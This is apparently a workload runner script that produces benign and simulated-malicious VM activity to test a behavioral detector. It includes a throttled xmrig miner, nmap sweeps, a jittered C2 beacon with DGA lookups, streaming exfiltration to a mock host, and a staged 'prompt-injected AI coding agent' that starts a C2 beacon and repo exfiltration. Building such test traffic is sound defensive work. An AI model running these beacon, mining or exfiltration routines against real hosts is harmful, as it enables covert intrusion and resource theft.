#!/usr/bin/env bash
set -euo pipefail

# Unified real-binary workload runner for Virtax microVMs.
# Dispatches via WORKLOAD env var or $1.
# All disk-intensive workloads use `/var/tmp` (real ext4 `/dev/vda` block device, NOT tmpfs `/tmp`).
WORKLOAD="${1:-${WORKLOAD:-benign-idle}}"
MOCK_HOST="${MOCK_HOST:-10.64.200.2}"
THREADS="${THREADS:-2}"
MINER_CPU_PCT="${MINER_CPU_PCT:-100}"
C2_INTERVAL="${C2_INTERVAL:-5}"
C2_JITTER="${C2_JITTER:-10}"
C2_PROTO="${C2_PROTO:-http}"
C2_DGA="${C2_DGA:-1}"
SCAN_MODE="${SCAN_MODE:-fast}"
EXFIL_RATE="${EXFIL_RATE:-8M}"
EXFIL_PROTO="${EXFIL_PROTO:-http}"
POLLER_INTERVAL="${POLLER_INTERVAL:-10}"

echo "[shade-workload] starting workload=${WORKLOAD} mock_host=${MOCK_HOST} threads=${THREADS}"

case "$WORKLOAD" in
  mock-hub)
    exec python3 /opt/shade-workloads/mock_endpoints.py
    ;;

  standby)
    exec sleep 86400
    ;;

  benign-idle)
    while true; do
      curl -fsS --max-time 3 "http://${MOCK_HOST}:8000/" >/dev/null 2>&1 || true
      sleep $((8 + RANDOM % 12))
    done
    ;;

  benign-idle-os)
    # Realistic quiet VM with OS housekeeping (sparse DNS/NTP-style UDP probes + long random quiet gaps)
    while true; do
      python3 -c "
import socket
try:
    u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    u.settimeout(1)
    u.sendto(b'\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03ntp\x05local\x00\x00\x01\x00\x01', ('${MOCK_HOST}', 5354))
    u.close()
except Exception:
    pass
" >/dev/null 2>&1 || true
      if [ $((RANDOM % 3)) -eq 0 ]; then
        curl -fsS --max-time 3 "http://${MOCK_HOST}:8000/health" >/dev/null 2>&1 || true
      fi
      sleep $((12 + RANDOM % 25))
    done
    ;;

  sim-ai-agent-pwned)
    # Signature Boxd Demo Case: legitimate llama.cpp AI coding agent that stays GREEN for 25s,
    # then gets prompt-injected mid-session and launches a C2 beacon + repo archive exfiltration!
    MODEL_PATH="/opt/shade-workloads/models/smollm2-135m-q4.gguf"
    LLAMA_BIN=""
    for cand in /usr/local/bin/llama-completion /usr/local/bin/llama-cli /usr/local/bin/llama-bench; do
      if [ -x "$cand" ]; then LLAMA_BIN="$cand"; break; fi
    done
    # Phase 1: run real legitimate llama.cpp inference continuously in background
    (
      while true; do
        if [ -n "$LLAMA_BIN" ] && [ -f "$MODEL_PATH" ]; then
          "$LLAMA_BIN" -m "$MODEL_PATH" -t "$THREADS" -n 256 --no-conversation --no-display-prompt \
            -p "Refactor the Virtax microVM scheduler for lower tail latency." </dev/null >/dev/null 2>&1 || true
        else
          sleep 2
        fi
        sleep 0.5
      done
    ) &
    # Stay 100% benign for 25s (matching sibling demo-benign-ai baseline!)
    sleep "${INJECT_DELAY_SEC:-25}"
    echo "[shade-workload] PROMPT INJECTION TRIGGERED: spawning covert C2 + repo archive exfiltration!"
    # Phase 2: covert C2 callback + streaming synthetic repo exfiltration toward MOCK_HOST
    (
      exec python3 -c "
import socket, time
while True:
    try:
        u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        u.settimeout(1)
        u.sendto(b'\xab\xcd\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x05exfil\x04repo\x00\x00\x01\x00\x01', ('1.1.1.1', 53))
        u.recvfrom(512); u.close()
    except Exception:
        pass
    try:
        s = socket.create_connection(('${MOCK_HOST}', 9000), 3)
        hdr = b'POST /exfil-repo HTTP/1.1\r\nHost: ${MOCK_HOST}\r\nContent-Length: 524288\r\nConnection: close\r\n\r\n'
        s.sendall(hdr)
        chunk = b'R' * 16384
        for _ in range(32):
            s.sendall(chunk)
            time.sleep(0.04)
        s.close()
    except Exception:
        time.sleep(1)
    time.sleep(1.5)
"
    )
    ;;

  benign-web)
    # Serves HTTP on :8080 and generates realistic bursty client traffic against mock-web
    python3 -m http.server 8080 >/dev/null 2>&1 &
    while true; do
      BURST=$((3 + RANDOM % 7))
      for _ in $(seq 1 "$BURST"); do
        curl -fsS --max-time 3 "http://${MOCK_HOST}:8000/?q=$RANDOM" >/dev/null 2>&1 || true
      done
      sleep $((1 + RANDOM % 4))
    done
    ;;

  benign-build)
    # Hard Negative #1: real gcc -O2 multi-file compilation loop writing to real ext4 /var/tmp
    mkdir -p /var/tmp/build_out
    cd /opt/shade-workloads/buildproj
    while true; do
      rm -f /var/tmp/build_out/obj_*.o /var/tmp/build_out/buildproj_bin
      for f in unit_*.c; do
        gcc -O2 -c "$f" -o "/var/tmp/build_out/obj_${f%.c}.o" || true
      done
      gcc -O2 main.c /var/tmp/build_out/obj_*.o -lm -o /var/tmp/build_out/buildproj_bin || true
      sync /var/tmp/build_out/buildproj_bin 2>/dev/null || true
      /var/tmp/build_out/buildproj_bin >/dev/null 2>&1 || true
      sleep 1
    done
    ;;

  benign-cargo)
    # Hard Negative #2: real `cargo build --release` on bundled multi-module pure-Rust project
    mkdir -p /var/tmp/cargo_target
    cd /opt/shade-workloads/rustproj
    while true; do
      rm -rf /var/tmp/cargo_target/release/deps/shade_bench* /var/tmp/cargo_target/release/shade_bench*
      CARGO_TARGET_DIR=/var/tmp/cargo_target cargo build --release --offline -j "$THREADS" >/dev/null 2>&1 || true
      /var/tmp/cargo_target/release/shade_bench >/dev/null 2>&1 || true
      rm -rf /var/tmp/cargo_target
      sleep 1
    done
    ;;

  benign-ai-cpu)
    # Hard Negative #3: REAL llama.cpp CPU inference on quantized Q4_K_M GGUF model (SmolLM2-135M)
    MODEL_PATH="/opt/shade-workloads/models/smollm2-135m-q4.gguf"
    LLAMA_BIN=""
    for cand in /usr/local/bin/llama-completion /usr/local/bin/llama-cli /usr/local/bin/llama-bench; do
      if [ -x "$cand" ]; then
        LLAMA_BIN="$cand"
        break
      fi
    done
    if [ -n "$LLAMA_BIN" ] && [ -f "$MODEL_PATH" ] && [ "${USE_FALLBACK_AI:-0}" != "1" ]; then
      PROMPTS=(
        "Explain how Linux KVM nested page tables and virtio rings work in microVMs."
        "Write a concise Rust implementation of a lock-free ring buffer with atomic head and tail pointers."
        "Compare gradient boosted decision trees and random forests for tabular security telemetry."
        "Summarize the trade-offs between TCP congestion control algorithms CUBIC and BBR."
      )
      idx=0
      while true; do
        prompt="${PROMPTS[$((idx % ${#PROMPTS[@]}))]}"
        if [[ "$LLAMA_BIN" == *llama-bench ]]; then
          "$LLAMA_BIN" -m "$MODEL_PATH" -t "$THREADS" -p 256 -n 256 -r 1 >/dev/null 2>&1 || true
        else
          "$LLAMA_BIN" -m "$MODEL_PATH" -t "$THREADS" -n 512 --no-conversation --no-display-prompt -p "$prompt" </dev/null >/dev/null 2>&1 || true
        fi
        idx=$((idx + 1))
        sleep 0.3
      done
    else
      exec /usr/local/bin/shade-ai-cpu "$THREADS"
    fi
    ;;

  benign-compress)
    # Hard Negative #4: zstd -10 / gzip + ffmpeg synthetic media transcoding on real ext4 /var/tmp
    mkdir -p /var/tmp/compress_work
    dd if=/dev/urandom of=/var/tmp/compress_work/sample.bin bs=1M count=24 conv=fsync 2>/dev/null
    while true; do
      zstd -T"${THREADS}" -10 -f /var/tmp/compress_work/sample.bin -o /var/tmp/compress_work/sample.bin.zst >/dev/null 2>&1 || true
      gzip -c /var/tmp/compress_work/sample.bin > /var/tmp/compress_work/sample.bin.gz 2>/dev/null || true
      ffmpeg -y -f lavfi -i testsrc=duration=4:size=640x360:rate=24 -c:v libx264 -preset fast /var/tmp/compress_work/clip.mp4 >/dev/null 2>&1 || true
      sync /var/tmp/compress_work 2>/dev/null || true
      rm -f /var/tmp/compress_work/sample.bin.zst /var/tmp/compress_work/sample.bin.gz /var/tmp/compress_work/clip.mp4
      sleep 1
    done
    ;;

  benign-db)
    # Hard Negative #5: realistic SQLite WAL OLTP transactions + index build + range queries on ext4
    exec python3 -u -c '
import os, random, sqlite3, time
os.makedirs("/var/tmp/dbwork", exist_ok=True)
db_path = "/var/tmp/dbwork/oltp.db"
conn = sqlite3.connect(db_path)
conn.execute("PRAGMA journal_mode=WAL;")
conn.execute("PRAGMA synchronous=NORMAL;")
conn.execute("CREATE TABLE IF NOT EXISTS events (id INTEGER PRIMARY KEY, acct INT, ts REAL, payload BLOB)")
conn.execute("CREATE INDEX IF NOT EXISTS idx_acct ON events(acct)")
blob = os.urandom(512)
step = 0
while True:
    cur = conn.cursor()
    cur.execute("BEGIN")
    for _ in range(400):
        cur.execute("INSERT INTO events(acct, ts, payload) VALUES (?, ?, ?)", (random.randint(1, 5000), time.time(), blob))
    cur.execute("SELECT acct, COUNT(*) FROM events WHERE acct BETWEEN ? AND ? GROUP BY acct", (random.randint(1, 2000), random.randint(2001, 5000)))
    cur.fetchall()
    conn.commit()
    step += 1
    if step % 25 == 0:
        conn.execute("DELETE FROM events WHERE id < (SELECT MAX(id) - 5000 FROM events)")
        conn.commit()
    time.sleep(0.15)
'
    ;;

  benign-dev-poller)
    # Hard Negative #6: periodic API/webhook poller (HTTP or HTTPS) + package fetch + ext4 writes
    mkdir -p /var/tmp/poller
    while true; do
      curl -fsS --max-time 3 "http://${MOCK_HOST}:8001/events" >/dev/null 2>&1 || true
      curl -fsS --max-time 3 "http://${MOCK_HOST}:8000/pkg" -o /var/tmp/poller/pkg.tmp 2>/dev/null || true
      gzip -c /var/tmp/poller/pkg.tmp > /var/tmp/poller/pkg.tmp.gz 2>/dev/null || true
      sleep $((POLLER_INTERVAL + RANDOM % 3))
    done
    ;;

  benign-pkg-sync)
    # Hard Negative #7: bursty multi-connection package download + tar/gzip extract (mimics npm/pip/apt)
    mkdir -p /var/tmp/pkgsync
    while true; do
      for i in 1 2 3 4 5 6; do
        curl -fsS --max-time 5 "http://${MOCK_HOST}:8000/pkg-$i-$RANDOM" -o "/var/tmp/pkgsync/p$i.bin" >/dev/null 2>&1 &
      done
      wait
      tar -czf /var/tmp/pkgsync/bundle.tar.gz /var/tmp/pkgsync/p*.bin >/dev/null 2>&1 || true
      tar -xzf /var/tmp/pkgsync/bundle.tar.gz -C /var/tmp/pkgsync >/dev/null 2>&1 || true
      sync /var/tmp/pkgsync 2>/dev/null || true
      sleep $((2 + RANDOM % 4))
    done
    ;;

  benign-backup)
    # Hard Negative #8: legitimate moderate bidirectional HTTPS sync (tests data_exfil FP resistance!)
    mkdir -p /var/tmp/backup_src
    dd if=/dev/urandom of=/var/tmp/backup_src/chunk.bin bs=1M count=1 conv=fsync 2>/dev/null
    while true; do
      curl -k -sS -H "Expect:" --max-time 15 --limit-rate 300K -X POST --data-binary @/var/tmp/backup_src/chunk.bin \
        "https://${MOCK_HOST}:8445/sync" -o /var/tmp/backup_src/manifest.bin >/dev/null 2>&1 || true
      sleep $((2 + RANDOM % 3))
    done
    ;;

  sim-miner)
    # Real open-source xmrig (RandomX) pointed STRICTLY at local mock Stratum server.
    # Supports real CPU throttling via cpulimit / SIGSTOP-SIGCONT duty wrapper so 25%-75% stealth miners
    # exhibit authentic RandomX L3 cache-miss physics even at low CPU!
    if [ -x /usr/local/bin/xmrig ] && [ "${USE_FALLBACK_MINER:-0}" != "1" ]; then
      XMRIG_ARGS=(
        -o "${MOCK_HOST}:3333"
        -u shade-mock-wallet
        -p x
        -a rx/0
        --threads="$THREADS"
        --keepalive
        --no-color
        --donate-level=0
      )
      if [ "${MINER_CPU_PCT}" -lt 95 ]; then
        /usr/local/bin/xmrig "${XMRIG_ARGS[@]}" &
        XPID=$!
        # Duty-cycle throttle real xmrig cleanly via 100ms SIGSTOP/SIGCONT windows
        exec python3 -c "
import os, signal, time
pid = $XPID
pct = max(15, min(95, int($MINER_CPU_PCT)))
period = 0.10
on_s = period * (pct / 100.0)
off_s = period - on_s
time.sleep(3.0)  # let RandomX scratchpad initialize cleanly
while True:
    try:
        os.kill(pid, signal.SIGCONT)
        time.sleep(on_s)
        os.kill(pid, signal.SIGSTOP)
        time.sleep(off_s)
    except ProcessLookupError:
        break
"
      else
        exec /usr/local/bin/xmrig "${XMRIG_ARGS[@]}"
      fi
    else
      exec /usr/local/bin/shade-sim-miner "$MOCK_HOST" "$THREADS" "$MINER_CPU_PCT"
    fi
    ;;

  sim-scanner)
    # Real nmap TCP connect sweeps pointed STRICTLY at isolated RFC-5737 blackhole subnet
    while true; do
      case "$SCAN_MODE" in
        stealth)
          # Slow stealth scan: ~5-15 ports per 10s
          nmap -sT -T2 -n -Pn --max-retries 0 --max-rate 8 --host-timeout 18s -p 21-260 198.51.100.10-14 >/dev/null 2>&1 || true
          ;;
        horizontal)
          # Horizontal sweep: few common ports across 180 IPs
          nmap -sT -T4 -n -Pn --min-rate 80 --max-retries 0 --host-timeout 4s -p 22,80,443,3389 198.51.100.1-180 >/dev/null 2>&1 || true
          ;;
        vertical)
          # Vertical deep port sweep: 1500 ports on 1 target IP
          nmap -sT -T4 -n -Pn --min-rate 120 --max-retries 0 --host-timeout 12s -p 1-1500 198.51.100.42 >/dev/null 2>&1 || true
          ;;
        medium)
          nmap -sT -T3 -n -Pn --min-rate 40 --max-retries 0 --host-timeout 10s -p 1-400 198.51.100.10-20 >/dev/null 2>&1 || true
          ;;
        *)
          nmap -sT -T5 -n -Pn --min-rate 200 --max-retries 0 --host-timeout 6s -p 1-600 198.51.100.1-10 >/dev/null 2>&1 || true
          ;;
      esac
      sleep 1
    done
    ;;

  sim-c2-beacon)
    # Periodic jittered C2 callback: supports HTTP (:8443) and TLS/HTTPS (:8444), with or without DGA NXDOMAIN
    if [ "$C2_PROTO" = "https" ] || [ "$C2_PROTO" = "tls" ]; then
      exec python3 -u -c "
import random, socket, ssl, time
host = '${MOCK_HOST}'
port = 8444
interval = float('${C2_INTERVAL}')
jitter = float('${C2_JITTER}') / 100.0
dga = int('${C2_DGA}')
ctx = ssl._create_unverified_context()
seq = 0
while True:
    try:
        with socket.create_connection((host, port), timeout=3) as raw:
            with ctx.wrap_socket(raw, server_hostname='shade-mock-hub.local') as s:
                req = f'POST /c2 HTTP/1.1\r\nHost: {host}\r\nContent-Length: 24\r\n\r\n{{\"id\":\"tls\",\"seq\":{seq:05d}}}'.encode()
                s.sendall(req)
                s.recv(512)
    except Exception:
        pass
    if dga and (seq % 2 == 0):
        try:
            socket.getaddrinfo(f'bcn-{seq:06x}.shade.invalid', 80)
        except Exception:
            pass
    seq += 1
    sleep_s = max(0.5, interval * (1.0 + random.uniform(-jitter, jitter)))
    time.sleep(sleep_s)
"
    else
      exec /usr/local/bin/shade-c2-beacon "$MOCK_HOST" 8443 "$C2_INTERVAL" "$C2_JITTER" "$C2_DGA"
    fi
    ;;

  sim-exfil)
    # Continuous ZERO-GAP streaming outbound exfiltration from real ext4 /var/tmp (HTTP or TLS HTTPS)
    mkdir -p /var/tmp/exfil_src
    if [ ! -f /var/tmp/exfil_src/data1.bin ]; then
      dd if=/dev/urandom of=/var/tmp/exfil_src/data1.bin bs=1M count=16 conv=fsync 2>/dev/null
    fi
    exec python3 -u -c "
import os, socket, ssl, time
host = '${MOCK_HOST}'
proto = '${EXFIL_PROTO}'
port = 9443 if proto in ('https', 'tls') else 9999
rate_str = '${EXFIL_RATE}'.upper().strip()
mult = 1024 * 1024 if rate_str.endswith('M') else (1024 if rate_str.endswith('K') else 1)
bps = float(rate_str.rstrip('MK')) * mult
chunk_sz = 16384 if bps >= 512 * 1024 else 4096
ctx = ssl._create_unverified_context()
while True:
    try:
        raw = socket.create_connection((host, port), timeout=5)
        s = ctx.wrap_socket(raw, server_hostname='shade-mock-hub.local') if proto in ('https', 'tls') else raw
        s.sendall(f'POST /upload HTTP/1.1\r\nHost: {host}\r\nTransfer-Encoding: chunked\r\n\r\n'.encode())
        t0 = time.monotonic()
        sent = 0
        with open('/var/tmp/exfil_src/data1.bin', 'rb') as f:
            while True:
                buf = f.read(chunk_sz)
                if not buf:
                    f.seek(0)
                    continue
                s.sendall(buf)
                sent += len(buf)
                expected = sent / bps
                dt = expected - (time.monotonic() - t0)
                if dt > 0.002:
                    time.sleep(min(dt, 0.2))
    except Exception:
        time.sleep(0.5)
"
    ;;

  *)
    echo "Unknown workload: $WORKLOAD" >&2
    exit 1
    ;;
esac
